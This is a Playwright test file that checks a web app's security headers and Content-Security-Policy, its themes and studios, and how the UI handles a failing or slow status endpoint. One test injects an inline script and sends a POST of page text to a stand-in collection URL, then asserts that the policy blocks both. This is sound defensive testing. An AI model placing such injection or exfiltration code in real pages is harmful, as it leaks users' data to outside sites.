// Phase 7: the page is served under the deployment's security headers (vercel.json, applied by serve-build.js),
// and the application works under them without a single policy violation.
const { test, expect } = require("./fixtures");
const mocks = require("./mocks");
const security = require("./security-headers");

/** Collects every Content-Security-Policy violation the page reports, from before its first script runs. */
async function watchPolicy(page) {
  await page.addInitScript(() => {
    window.__violations = [];
    document.addEventListener("securitypolicyviolation", (event) =>
      window.__violations.push(`${event.violatedDirective} ${event.blockedURI}`));
  });
  return () => page.evaluate(() => window.__violations);
}

test("pages carry the deployment's security headers, and the policy matches the build", async ({ page }) => {
  const response = await page.goto("/");
  const headers = response.headers();
  const expected = security.pageHeaders();
  expect(Object.keys(expected).sort()).toEqual(["Content-Security-Policy", "Cross-Origin-Opener-Policy", "Permissions-Policy",
    "Referrer-Policy", "X-Content-Type-Options", "X-Frame-Options"]);
  for (const [name, value] of Object.entries(expected)) expect(headers[name.toLowerCase()]).toBe(value);
  expect(headers["permissions-policy"]).toContain("microphone=(self)");
  expect(security.problems(require("path").resolve(__dirname, "..", "build"))).toEqual([]);
});

test("both studios, both themes and a result work without any policy violation", async ({ page }) => {
  const violations = await watchPolicy(page);
  await page.route("**/api/generate", (route) => route.fulfill({ json: mocks.generateWithFindings }));
  await page.goto("/");
  await page.getByTestId("main-input").fill("We can deliver 40 chairs on 12 March.");
  await page.getByTestId("generate-btn").click();
  await expect(page.getByTestId("output-section")).toBeVisible();
  await page.getByTestId("theme-dark").click();
  await expect(page.locator("html")).toHaveAttribute("data-theme", "dark");
  await page.getByTestId("studio-conversation").click();
  await expect(page.getByTestId("conversation-studio")).toBeVisible();
  await page.getByTestId("theme-light").click();
  await page.reload();                       // the saved theme is applied by the inline script the policy lists by hash
  await expect(page.locator("html")).toHaveAttribute("data-theme", "light");
  expect(await violations()).toEqual([]);
});

test("the policy is in force: an injected inline script and a request to another site are blocked", async ({ page }) => {
  const violations = await watchPolicy(page);
  await page.goto("/");
  const ran = await page.evaluate(async () => {
    const script = document.createElement("script");
    script.textContent = "window.__injected = true";
    document.head.appendChild(script);
    let reached = "blocked";
    try {
      await fetch("https://example.org/collect", { method: "POST", body: "text", mode: "no-cors" });
      reached = "sent";
    } catch { /* refused by connect-src */ }
    return { injected: window.__injected === true, reached };
  });
  expect(ran).toEqual({ injected: false, reached: "blocked" });
  const seen = (await violations()).join(" | ");
  expect(seen).toContain("script-src");
  expect(seen).toContain("connect-src");
});

test("Conversation Studio is not shown when the server reports it unavailable, and Writing Studio works", async ({ page }) => {
  await page.route("**/api/conversation/status", (route) => route.fulfill({ json: { available: false, mock: false } }));
  await page.goto("/");
  await expect(page.getByTestId("studio-switch")).not.toHaveClass(/is-pending/);
  await expect(page.getByTestId("studio-conversation")).toHaveCount(0);
  await expect(page.getByTestId("studio-panel-conversation")).toHaveCount(0);
  await expect(page.getByTestId("studio-writing")).toBeVisible();
  await expect(page.getByTestId("main-input")).toBeVisible();
});

test("Conversation Studio is not shown when the status request fails", async ({ page }) => {
  await page.route("**/api/conversation/status", (route) => route.fulfill({ status: 503, json: { detail: "down" } }));
  await page.goto("/");
  await expect(page.getByTestId("studio-switch")).not.toHaveClass(/is-pending/);
  await expect(page.getByTestId("studio-conversation")).toHaveCount(0);
});

test("while the answer is pending the button is invisible and keeps its place, so nothing moves when it appears", async ({ page }) => {
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  await page.route("**/api/conversation/status", async (route) => {
    await gate;
    await route.fulfill({ json: { available: true, mock: false } });
  });
  await page.goto("/");
  const button = page.getByTestId("studio-conversation");
  await expect(page.getByTestId("studio-switch")).toHaveClass(/is-pending/);
  await expect(button).toBeHidden();
  await page.evaluate(() => document.fonts.ready);   // the web font changes the text's width; measure after it
  const before = await page.getByTestId("studio-writing").boundingBox();
  release();
  await expect(button).toBeVisible();
  expect(await page.getByTestId("studio-writing").boundingBox()).toEqual(before);
});
